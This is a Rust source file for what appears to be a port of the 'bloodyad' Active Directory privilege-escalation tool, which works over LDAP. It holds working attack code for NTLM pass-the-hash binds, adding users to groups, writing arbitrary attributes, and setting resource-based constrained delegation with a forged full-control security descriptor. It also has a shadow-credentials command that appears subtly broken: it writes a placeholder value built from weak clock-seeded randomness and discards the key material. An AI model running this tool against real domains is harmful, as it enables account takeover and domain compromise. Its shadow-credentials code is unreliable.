// bloodyad (Rust port) — AD privilege escalation CLI over LDAP.
// FOR AUTHORIZED TESTING ONLY. Use only against domains you are permitted to test.
//
// Usage:
//   bloodyad -u USER -p PASS -d DOMAIN --host DC_IP [--nt-hash H] [--base-dn DN] <command>
//
// Commands:
//   get <object> [attr]                 read attributes
//   set <object> <attr> <values...>      replace attribute values
//   add <object> <attr> <values...>      add attribute values
//   remove <object> <attr> [values...]   delete values (or the whole attribute)
//   group add <group> <member>           add member to a group
//   group remove <group> <member>        remove member from a group
//   rbcd add <target> <delegate>         set msDS-AllowedToActOnBehalfOfOtherIdentity
//   shadow <target>                     append a keyCredentialLink (shadow credentials)
//
// Auth: simple bind (password) or NTLM (password or --nt-hash, pass-the-hash).

use anyhow::{anyhow, bail, Result};
use bloodyad::ber::{self, filter_eq};
use bloodyad::ldap::LdapClient;
use bloodyad::ntlm;
use bloodyad::sid;
use clap::{Parser, Subcommand};

#[derive(Parser, Debug)]
#[command(name = "bloodyad", version = "2.0.0",
          about = "AD privilege escalation CLI over LDAP (Rust port, authorized testing only)")]
struct Args {
    /// Username (user, user@domain or DOMAIN\\user)
    #[arg(short = 'u', long)]
    username: String,
    /// Password
    #[arg(short = 'p', long, default_value = "")]
    password: String,
    /// AD domain (e.g. TEST.LOCAL)
    #[arg(short = 'd', long)]
    domain: String,
    /// Domain controller / LDAP host
    #[arg(long)]
    host: String,
    /// LDAP port
    #[arg(long, default_value_t = 389)]
    port: u16,
    /// NT hash for pass-the-hash (hex)
    #[arg(long)]
    nt_hash: Option<String>,
    /// Override the base DN
    #[arg(long)]
    base_dn: Option<String>,
    #[command(subcommand)]
    command: Cmd,
}

#[derive(Subcommand, Debug)]
enum Cmd {
    /// Read attributes of an object
    Get { object: String, attr: Option<String> },
    /// Replace attribute values
    Set { object: String, attr: String, values: Vec<String> },
    /// Add attribute values
    Add { object: String, attr: String, values: Vec<String> },
    /// Delete values (or the whole attribute when no values are given)
    Remove { object: String, attr: String, values: Vec<String> },
    /// Group membership
    #[command(subcommand)]
    Group(GroupCmd),
    /// Resource-based constrained delegation
    #[command(subcommand)]
    Rbcd(RbcdCmd),
    /// Add shadow credentials (keyCredentialLink) to an object
    Shadow { target: String },
}

#[derive(Subcommand, Debug)]
enum GroupCmd {
    Add { group: String, member: String },
    Remove { group: String, member: String },
}

#[derive(Subcommand, Debug)]
enum RbcdCmd {
    Add { target: String, delegate: String },
}

fn domain_to_dn(domain: &str) -> String {
    domain.split('.').map(|p| format!("DC={}", p)).collect::<Vec<_>>().join(",")
}

fn printable(v: &[u8]) -> String {
    if !v.is_empty() && v.iter().all(|&b| b.is_ascii_graphic() || b == b' ') {
        String::from_utf8_lossy(v).to_string()
    } else if v.is_empty() {
        String::new()
    } else {
        v.iter().map(|b| format!("{:02x}", b)).collect()
    }
}

fn hex(v: &[u8]) -> String {
    v.iter().map(|b| format!("{:02x}", b)).collect()
}

fn rand_bytes(n: usize) -> Vec<u8> {
    let nanos = std::time::SystemTime::now()
        .duration_since(std::time::UNIX_EPOCH)
        .map(|d| d.as_nanos() as u64)
        .unwrap_or(0);
    let mut x = nanos ^ ((std::process::id() as u64) << 32);
    (0..n).map(|_| {
        x ^= x << 13;
        x ^= x >> 7;
        x ^= x << 17;
        (x & 0xFF) as u8
    }).collect()
}

fn build_sd(delegate_sid: &[u8]) -> Vec<u8> {
    let owner = sid::sid_from_string("S-1-5-32-544");
    let group = sid::sid_from_string("S-1-5-32-544");

    let mut ace = Vec::new();
    ace.push(0u8); // ACCESS_ALLOWED_ACE_TYPE
    ace.push(0u8); // flags
    let ace_size = 4 + 4 + delegate_sid.len();
    ace.extend_from_slice(&(ace_size as u16).to_le_bytes());
    ace.extend_from_slice(&0x000F_01FFu32.to_le_bytes()); // FULL_CONTROL
    ace.extend_from_slice(delegate_sid);

    let mut dacl = Vec::new();
    dacl.push(2u8); // revision
    dacl.push(0u8);
    dacl.extend_from_slice(&((8 + ace.len()) as u16).to_le_bytes());
    dacl.extend_from_slice(&1u16.to_le_bytes()); // ace count
    dacl.extend_from_slice(&0u16.to_le_bytes());
    dacl.extend_from_slice(&ace);

    let mut out = vec![1u8, 0u8];
    out.extend_from_slice(&0x8004u16.to_le_bytes()); // self-relative | dacl present
    let owner_off = 20u32;
    let group_off = owner_off + owner.len() as u32;
    let dacl_off = group_off + group.len() as u32;
    out.extend_from_slice(&owner_off.to_le_bytes());
    out.extend_from_slice(&group_off.to_le_bytes());
    out.extend_from_slice(&0u32.to_le_bytes());
    out.extend_from_slice(&dacl_off.to_le_bytes());
    out.extend_from_slice(&owner);
    out.extend_from_slice(&group);
    out.extend_from_slice(&dacl);
    out
}

fn key_credential_link() -> String {
    use sha2::{Digest, Sha256};
    let material = rand_bytes(32);
    let r = rand_bytes(16);
    let guid = format!(
        "{:08X}-{:04X}-{:04X}-{:04X}-{:012X}",
        u32::from_be_bytes([r[0], r[1], r[2], r[3]]),
        u16::from_be_bytes([r[4], r[5]]),
        u16::from_be_bytes([r[6], r[7]]),
        u16::from_be_bytes([r[8], r[9]]),
        u64::from_be_bytes([0, 0, r[10], r[11], r[12], r[13], r[14], r[15]]) >> 16
    );
    let mut h = Sha256::new();
    h.update(&material);
    let digest: String = h.finalize().iter().map(|b| format!("{:02x}", b)).collect();
    format!("B:{}:{}:{}", guid, digest, hex(&material))
}

fn resolve_dn(client: &mut LdapClient, base_dn: &str, sam: &str) -> Result<String> {
    let es = client.search(base_dn, filter_eq("sAMAccountName", sam), &["distinguishedName"])?;
    es.first()
        .map(|e| e.dn.clone())
        .ok_or_else(|| anyhow!("object not found: {}", sam))
}

fn main() -> Result<()> {
    let args = Args::parse();
    let base_dn = args.base_dn.clone().unwrap_or_else(|| domain_to_dn(&args.domain));

    let mut client = LdapClient::connect(&args.host, args.port)?;
    match &args.nt_hash {
        Some(h) => {
            let raw = ntlm::parse_hex(h).ok_or_else(|| anyhow!("invalid --nt-hash (expected 32 hex chars)"))?;
            if raw.len() != 16 { bail!("--nt-hash must be 16 bytes (32 hex chars)"); }
            let mut nt = [0u8; 16];
            nt.copy_from_slice(&raw);
            client.bind_ntlm(&args.username, &args.domain, &nt)?;
            println!("[+] NTLM bind as {}\\{} (pass-the-hash)", args.domain, args.username);
        }
        None => {
            let dn = if args.username.contains('@') {
                args.username.clone()
            } else {
                format!("{}@{}", args.username, args.domain.to_lowercase())
            };
            client.bind_simple(&dn, &args.password)?;
            println!("[+] simple bind as {}", dn);
        }
    }

    match &args.command {
        Cmd::Get { object, attr } => {
            let attrs: Vec<&str> = match attr { Some(a) => vec![a.as_str()], None => vec!["*"] };
            let es = client.search_scoped(object, 0, ber::filter_present("objectClass"), &attrs)?;
            if es.is_empty() { bail!("object not found: {}", object); }
            for e in &es {
                println!("{}", e.dn);
                for (k, vals) in &e.attrs {
                    if let Some(a) = attr {
                        if !k.eq_ignore_ascii_case(a) { continue; }
                    }
                    for v in vals {
                        println!("  {}: {}", k, printable(v));
                    }
                }
            }
        }
        Cmd::Set { object, attr, values } => {
            let vals: Vec<Vec<u8>> = values.iter().map(|v| v.as_bytes().to_vec()).collect();
            let rc = client.modify(object, 2, attr, &vals)?;
            println!("[+] replace {} on {} -> result {}", attr, object, rc);
            if rc != 0 { std::process::exit(1); }
        }
        Cmd::Add { object, attr, values } => {
            let vals: Vec<Vec<u8>> = values.iter().map(|v| v.as_bytes().to_vec()).collect();
            let rc = client.modify(object, 0, attr, &vals)?;
            println!("[+] add {} on {} -> result {}", attr, object, rc);
            if rc != 0 { std::process::exit(1); }
        }
        Cmd::Remove { object, attr, values } => {
            let vals: Vec<Vec<u8>> = values.iter().map(|v| v.as_bytes().to_vec()).collect();
            let rc = client.modify(object, 1, attr, &vals)?;
            println!("[+] delete {} on {} -> result {}", attr, object, rc);
            if rc != 0 { std::process::exit(1); }
        }
        Cmd::Group(g) => match g {
            GroupCmd::Add { group, member } => {
                let mdn = resolve_dn(&mut client, &base_dn, member)?;
                let rc = client.modify(group, 0, "member", &[mdn.clone().into_bytes()])?;
                println!("[+] added {} to {} -> result {}", mdn, group, rc);
                if rc != 0 { std::process::exit(1); }
            }
            GroupCmd::Remove { group, member } => {
                let mdn = resolve_dn(&mut client, &base_dn, member)?;
                let rc = client.modify(group, 1, "member", &[mdn.clone().into_bytes()])?;
                println!("[+] removed {} from {} -> result {}", mdn, group, rc);
                if rc != 0 { std::process::exit(1); }
            }
        },
        Cmd::Rbcd(RbcdCmd::Add { target, delegate }) => {
            // Accept either a full DN or a sAMAccountName for both objects.
            let target_dn = if target.contains('=') { target.clone() }
                            else { resolve_dn(&mut client, &base_dn, target)? };
            let delegate_dn = if delegate.contains('=') { delegate.clone() }
                              else { resolve_dn(&mut client, &base_dn, delegate)? };
            let es = client.search_scoped(&delegate_dn, 0, ber::filter_present("objectClass"), &["objectSid"])?;
            let dsid = es.first()
                .and_then(|e| e.first_bytes("objectSid"))
                .ok_or_else(|| anyhow!("cannot read objectSid of {}", delegate_dn))?;
            let sd = build_sd(dsid);
            let rc = client.modify(&target_dn, 2, "msDS-AllowedToActOnBehalfOfOtherIdentity", &[sd])?;
            println!("[+] RBCD set on {} for {} -> result {}", target_dn, delegate_dn, rc);
            if rc != 0 { std::process::exit(1); }
        }
        Cmd::Shadow { target } => {
            let kcl = key_credential_link();
            let rc = client.modify(target, 0, "keyCredentialLink", &[kcl.clone().into_bytes()])?;
            println!("[+] keyCredentialLink added to {} ({}...) -> result {}",
                     target, &kcl[..kcl.len().min(40)], rc);
            if rc != 0 { std::process::exit(1); }
        }
    }
    Ok(())
}
